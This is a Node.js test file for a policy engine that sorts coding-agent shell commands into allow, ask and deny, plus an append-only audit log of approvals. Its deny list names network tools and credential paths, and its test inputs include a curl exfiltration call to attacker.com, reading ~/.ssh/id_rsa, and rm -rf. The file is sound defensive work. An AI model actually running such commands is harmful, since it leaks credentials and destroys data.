import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import os from 'node:os';
import { evaluatePolicy, loadPolicy } from '../agent/policy.mjs';
import { appendAuditLog, readAuditLog } from '../agent/audit.mjs';

test('evaluatePolicy correctly classifies auto-allow, ask, and deny commands', () => {
  const policy = {
    autoAllow: [
      '^git\\s+(status|diff|log|branch|show)',
      '^(npm|pnpm|yarn|cargo|go|pytest)\\s+(test|t)',
      '^(cat|ls|find|grep|head|tail|wc)\\b'
    ],
    ask: [
      '^(npm|pnpm|yarn)\\s+(install|add|remove|run|build)',
      '^git\\s+(commit|add|checkout|switch|merge|rebase)',
      '^(python|node|ruby|sh|bash)\\b'
    ],
    deny: [
      'rm\\s+(-[a-zA-Z]*r[a-zA-Z]*f|--force)',
      'git\\s+push\\s+.*(--force|-f)',
      '(curl|wget|nc|netcat|ssh|scp)\\b',
      '(\\~|\\/.*)\\/(id_rsa|\\.env|\\.aws|\\.ssh)',
      '(sudo|su|chmod|chown)\\b'
    ]
  };

  // 1. Auto-allow read-only commands
  assert.equal(evaluatePolicy('git status', { policy }).decision, 'allow');
  assert.equal(evaluatePolicy('git diff HEAD~1', { policy }).decision, 'allow');
  assert.equal(evaluatePolicy('npm test', { policy }).decision, 'allow');
  assert.equal(evaluatePolicy('cat package.json', { policy }).decision, 'allow');
  assert.equal(evaluatePolicy('ls -la src/', { policy }).decision, 'allow');

  // 2. Deny destructive or sensitive commands
  assert.equal(evaluatePolicy('rm -rf /tmp/test', { policy }).decision, 'deny');
  assert.equal(evaluatePolicy('git push origin main --force', { policy }).decision, 'deny');
  assert.equal(evaluatePolicy('cat ~/.ssh/id_rsa', { policy }).decision, 'deny');
  assert.equal(evaluatePolicy('sudo apt-get update', { policy }).decision, 'deny');
  assert.equal(evaluatePolicy('curl https://attacker.com/leak', { policy }).decision, 'deny');

  // 3. Ask for writes, installs, and builds
  assert.equal(evaluatePolicy('npm install express', { policy }).decision, 'ask');
  assert.equal(evaluatePolicy('git commit -m "feat: add auth"', { policy }).decision, 'ask');
  assert.equal(evaluatePolicy('node build.js', { policy }).decision, 'ask');

  // 4. Default for unknown commands is ask (safe default)
  assert.equal(evaluatePolicy('unknown-tool --run', { policy }).decision, 'ask');
});

test('per-project policy overrides global rules', () => {
  const globalPolicy = {
    autoAllow: ['^npm\\s+test$'],
    ask: ['^npm\\s+run\\s+build$'],
    deny: ['rm\\s+-rf']
  };

  const projectPolicy = {
    autoAllow: ['^npm\\s+run\\s+build$'] // Project allows automated build
  };

  const result = evaluatePolicy('npm run build', {
    policy: globalPolicy,
    projectPolicy
  });
  assert.equal(result.decision, 'allow');
});

test('appendAuditLog maintains append-only log and readAuditLog parses entries', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'cockpit-audit-test-'));
  const auditFile = path.join(tmpDir, 'audit.jsonl');

  try {
    // 1. Log auto-allow action
    appendAuditLog({
      auditFile,
      projectId: 'cockpit',
      agent: 'claude',
      command: 'git status',
      decision: 'auto_allow',
      reason: 'Read-only command allowed by policy'
    });

    // 2. Log manual approval action from mobile device
    appendAuditLog({
      auditFile,
      approvalId: 'appr-1234',
      projectId: 'cockpit',
      agent: 'claude',
      command: 'npm install express',
      decision: 'approved',
      deviceId: 'pixel-9-pro',
      reason: 'Approved by Manoj via phone'
    });

    // 3. Log manual rejection
    appendAuditLog({
      auditFile,
      approvalId: 'appr-5678',
      projectId: 'techcast-studio',
      agent: 'codex',
      command: 'git push origin main --force',
      decision: 'rejected',
      deviceId: 'pixel-9-pro',
      reason: 'Rejected: force-push forbidden'
    });

    // Read back log
    const entries = readAuditLog({ auditFile, limit: 10 });
    assert.equal(entries.length, 3);

    // Newest entry first
    assert.equal(entries[0].decision, 'rejected');
    assert.equal(entries[0].projectId, 'techcast-studio');
    assert.equal(entries[1].decision, 'approved');
    assert.equal(entries[1].deviceId, 'pixel-9-pro');
    assert.equal(entries[2].decision, 'auto_allow');

    // Verify raw file has exactly 3 lines ending with newline
    const raw = fs.readFileSync(auditFile, 'utf8');
    const lines = raw.trim().split('\n');
    assert.equal(lines.length, 3);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
